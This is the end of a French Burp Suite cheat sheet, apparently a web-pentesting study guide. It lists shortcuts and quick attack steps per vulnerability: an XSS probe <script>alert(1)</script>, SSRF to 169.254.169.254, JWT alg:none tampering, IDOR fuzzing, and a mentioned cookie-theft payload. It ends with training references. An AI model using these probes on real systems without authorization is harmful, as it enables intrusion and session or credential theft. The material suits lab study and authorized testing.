Ctrl+R    → Send (envoyer la requête)
Ctrl+G    → Go (même chose)

Dans Intruder :
Ctrl+I    → Ajouter une position (§§)
```

```
Réflexe par type de vulnérabilité :

SQLi suspectée       → Repeater → apostrophe → ORDER BY → UNION → SLEEP
XSS suspecté         → Repeater → <script>alert(1)</script> → payload vol cookie
IDOR suspecté        → Intruder → Sniper sur l'ID → trier par Length
JWT présent          → Decoder → décoder → modifier role/id → alg:none → JWT Editor
CSRF suspect         → clic droit → "Generate CSRF PoC"
SSRF suspecté        → remplacer URL par 127.0.0.1 ou 169.254.169.254
Répertoires cachés   → Intruder ou ffuf sur la wordlist common.txt
Erreur 500 reçue     → noter le payload, creuser → injection potentielle
Erreur 403 reçue     → noter l'endpoint, tester d'autres méthodes HTTP (GET→POST, etc.)
```

```
Checks rapides sur n'importe quelle requête POST :

→ Y a-t-il un CSRF token ? Est-il vérifié côté serveur ?
→ Y a-t-il un JWT ? Quel est le payload ? Le rôle est-il là ?
→ Y a-t-il un paramètre avec un ID numérique ? → IDOR
→ Y a-t-il un paramètre avec une URL ? → SSRF
→ Y a-t-il du texte libre dans le body ? → XSS, Template Injection
→ La réponse contient-elle des données d'autres utilisateurs ? → contrôle d'accès
```

---

## Références

* [PortSwigger Web Security Academy](https://portswigger.net/web-security) — Labs gratuits, les meilleurs
* [Burp Suite Documentation officielle](https://portswigger.net/burp/documentation)
* [TryHackMe — Burp Suite room](https://tryhackme.com/module/learn-burp-suite)
* [HackTricks — Burp](https://book.hacktricks.xyz/pentesting-web/burp-suite)
* [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings) — Listes de payloads par type de vulnérabilité
* [SecLists](https://github.com/danielmiessler/SecLists) — Wordlists pour Intruder et fuzzing

---